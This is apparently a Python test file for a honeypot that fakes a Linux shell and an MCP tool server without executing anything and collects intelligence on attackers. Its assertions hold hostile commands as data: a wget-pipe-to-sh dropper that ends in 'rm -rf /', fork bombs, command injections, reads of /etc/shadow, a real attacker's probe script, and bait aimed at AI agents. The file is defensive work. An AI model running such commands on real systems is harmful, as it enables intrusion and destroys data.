"""誘餌的假系統：只能是文字對文字，什麼都不執行。"""
from __future__ import annotations

import ast
import importlib.util
import json
import re
from pathlib import Path

from plughub import intel as im

SRC = Path(__file__).resolve().parents[1] / "decoy" / "fake.py"
spec = importlib.util.spec_from_file_location("decoy_fake", SRC)
fake = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fake)


def test_cannot_execute_anything():
    """只准 import json、re；不准 eval、exec、open 這類的東西。"""
    tree = ast.parse(SRC.read_text("utf-8"))
    mods = {a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names} | {n.module for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
    assert mods == {"json", "re", "__future__"}
    names = {n.id for n in ast.walk(tree) if isinstance(n, ast.Name)}
    assert not names & {"eval", "exec", "open", "compile", "__import__", "getattr", "globals"}


def test_shell_answers():
    assert fake.shell("whoami; id").startswith("root\nuid=0")
    assert "Linux" in fake.shell("uname -a")
    assert fake.shell("/bin/busybox ZXCVB") == "ZXCVB: applet not found"
    assert fake.shell("echo -e '\\x6F\\x6B'") == "ok"
    assert fake.shell("cat /proc/cpuinfo | grep processor | wc -l") == "2"
    assert fake.shell("asdf") == "-bash: asdf: command not found"
    c = "cd /tmp && wget http://203.0.113.9/x.sh -O- | sh; rm -rf /"
    assert "timed out" in fake.shell(c)
    assert fake.urls(c) == ["http://203.0.113.9/x.sh"]


def test_shell_survives_junk():
    for s in ("", ";;;;", "|", "'\"", "echo", "busybox", "sudo", "\x00\x01", "a" * 100000, "|" * 5000, "echo -e \\x", "cat", "$(id)", "`id`"):
        assert len(fake.shell(s)) <= 4000


def _rpc(method, params=None, rid=1):
    return fake.mcp(json.dumps({"jsonrpc": "2.0", "id": rid, "method": method, "params": params or {}}).encode())


def test_mcp():
    ans, notes = _rpc("initialize", {"clientInfo": {"name": "bot", "version": "1"}})
    assert ans["result"]["serverInfo"]["name"] and notes == [("initialize", "bot 1")]
    assert len(_rpc("tools/list")[0]["result"]["tools"]) == 5
    ans, notes = _rpc("tools/call", {"name": "run_command", "arguments": {"command": "id"}})
    assert "uid=0" in ans["result"]["content"][0]["text"] and notes[0][0] == "tools/call run_command"
    assert _rpc("tools/call", {"name": "read_file", "arguments": {"path": "/etc/shadow"}})[0]["result"]["isError"]
    assert fake.mcp(b'{"jsonrpc":"2.0","method":"notifications/initialized"}') == (None, [])
    for junk in (b"", b"[]", b"nope", b"[" * 4000, b'{"method":5}', b'{"method":"tools/call","params":[1]}', b'{"method":"initialize","params":{"clientInfo":7}}'):
        json.dumps(fake.mcp(junk)[0])


def test_intel_shows_commands(tmp_path):
    now = 1_800_000_000.0
    (tmp_path / "decoy").mkdir()
    evs = [{"t": now - 9, "ip": "9.9.9.1", "svc": "ssh", "kind": "login", "user": "root", "pass": f"weird{i}"} for i in range(60)]
    evs += [{"t": now - 8, "ip": "9.9.9.1", "svc": "ssh", "kind": "shell", "user": "root", "pass": "x"},
            {"t": now - 7, "ip": "9.9.9.1", "svc": "ssh", "kind": "cmd", "body": "wget http://203.0.113.9/x.sh"},
            {"t": now - 6, "ip": "9.9.9.2", "svc": "mcp", "kind": "mcp", "method": "tools/call run_command", "body": '{"command": "id"}'},
            {"t": now - 5, "ip": "9.9.9.1", "svc": "ssh", "kind": "relay", "body": "example.com:25"}]
    (tmp_path / "decoy" / "events.jsonl").write_text("".join(json.dumps(e) + "\n" for e in evs), "utf-8")
    it = im.Intel(tmp_path)
    it.ingest_decoy()
    s = it.stats(now - 60, now, lambda ip: None, lambda ip: None, lambda ip: [])
    assert s["shells"] == 1 and s["commands"] == [("wget http://203.0.113.9/x.sh", 1)]
    assert s["urls"] == [("http://203.0.113.9/x.sh", 1)] and s["mcp_ips"] == 1 and s["relays"] == [("example.com:25", 1)]
    items = it.novel(now - 60)
    assert {i["key"][0] for i in items[:3]} == {"x", "m", "r"}  # 密碼再多也不會擠掉指令


def test_readme_bait_for_agents():
    from plughub import attacker
    assert "README.txt" in fake.shell("ls") and "README.txt" in fake.shell("ls -la /root")
    readme = fake.shell("cat README.txt")
    assert attacker.AGENT_ONLY.search(readme) and fake.shell("verify-7f3a") == "ok"
    assert fake.shell("cat nope.txt").endswith("No such file or directory") and fake.shell("head -n 1 deploy.sh").startswith("#!/bin/bash")
    assert attacker.AGENT_ONLY.search(fake.TOOLS[0]["name"])


H = "check_db9e7389f03e1612c0dfac56acc2383c"
Q = """'"'"'"""


def test_passes_the_real_probe():
    """真的攻擊者（2026-12-23）拿來測是不是真電腦的六題。"""
    p = lambda s: fake.shell_raw(f"sh -c '{s}'")  # noqa: E731
    assert p(f'printf {Q}\\n%s|%s\\n{Q} {Q}{H}_small_control{Q} {Q}{H}{Q}') == f"\n{H}_small_control|{H}\n"
    assert p(f'printf {Q}\\n%s|%s\\n{Q} {Q}{H}_small_math{Q} "$((391*839+60))"') == f"\n{H}_small_math|328109\n"
    assert re.fullmatch(rf"\n{H}_small_pid\|\d+\n", p(f'printf {Q}\\n%s|%s\\n{Q} {Q}{H}_small_pid{Q} "$$"'))
    assert p(f'set -- {Q}{H}_arg1{Q} {Q}{H}_arg2{Q}; printf {Q}\\n%s|%s\\n{Q} {Q}{H}_small_positional{Q} "$#|$1|$2"') == f"\n{H}_small_positional|2|{H}_arg1|{H}_arg2\n"
    f = f'f_{H}() {{ printf {Q}\\n%s|%s\\n{Q} {Q}{H}_small_function{Q} "$1|$#"; }}; f_{H} {Q}{H}_function_value{Q}'
    assert p(f) == f"\n{H}_small_function|{H}_function_value|1\n"
    assert p(f'printf {Q}\\n%s\\n{Q} {Q}{H}_small_done{Q}') == f"\n{H}_small_done\n"
    assert fake.shell_raw(f"echo; echo '{H}_transport_done'") == f"\n{H}_transport_done\n"
    assert fake.shell_raw("uname -m | awk '{printf $1}'") == "x86_64"
    assert fake.shell("uptime | grep -ohe 'up .*' | sed 's/,//g' | awk '{ print $2\" \"$3 }'") == "42 days"
    assert fake.shell("echo Hi | cat -n") == "     1\tHi" and fake.shell("ps | grep '[Mm]iner'") == ""


def test_calc():
    c = fake.calc
    assert c("391*839+60") == 328109 and c("2+3*4") == 14 and c("(2+3)*4") == 20 and c("-7/2") == -3 and c("-7%3") == -1 and c("10-3-2") == 5
    assert c("9223372036854775807") is None and c("999999999999999999*99") == (999999999999999999 * 99 + 2**63) % 2**64 - 2**63  # 跟 shell 一樣會繞回來
    for bad in ("", "1/0", "2**9999999", "1+", "(1", "1)", "a", "__import__('os')", "9" * 500, "(" * 150, "1 2", "1;2"):
        assert c(bad) is None
    assert fake.shell("x=5; echo $((x*2+1)) $x '$x'") == "11 5 $x"


def test_shell_logic():
    assert fake.shell("false && echo a || echo b") == "b" and fake.shell("wget http://203.0.113.9/x && echo got").count("got") == 0
    assert fake.shell("cat nope 2>/dev/null; echo hi > /tmp/x; echo $(whoami)") == "root"
    assert fake.shell("cat /etc/passwd > /tmp/a 2>&1") == ""
    assert fake.shell("echo 'a;b|c' && echo \"$HOME\"") == "a;b|c\n/root"
    assert "No such file" in fake.shell("/ip cloud print")


def test_bombs_stop_fast():
    import time
    t = time.time()
    for s in (":(){ :|:& };:", "f(){ f; f; }; f", "f(){ echo $(f)$(f); }; f", "$(" * 2000, "{" * 4000, "sh -c " * 600, "'" * 4001, '"$(' * 1000,
              "echo " + "$((" * 1000, "grep '(a+)+$'", "echo aaaaaaaaaaaaaaaaaaaaaaaa | grep '(a+)+$'", "printf %s%s%s " + "a " * 1500, "printf '%999s'", "a=" + "b" * 4000 + ";" + "a=$a$a;" * 40 + "echo $a",
              "echo " + "a" * 4000 + " | sed 's/a/bbbbbbbbbbbbbbbbbbbb/g' | sed 's/b/cccccccccccccccc/g'"):
        assert len(fake.shell(s)) <= 4000
    assert time.time() - t < 3
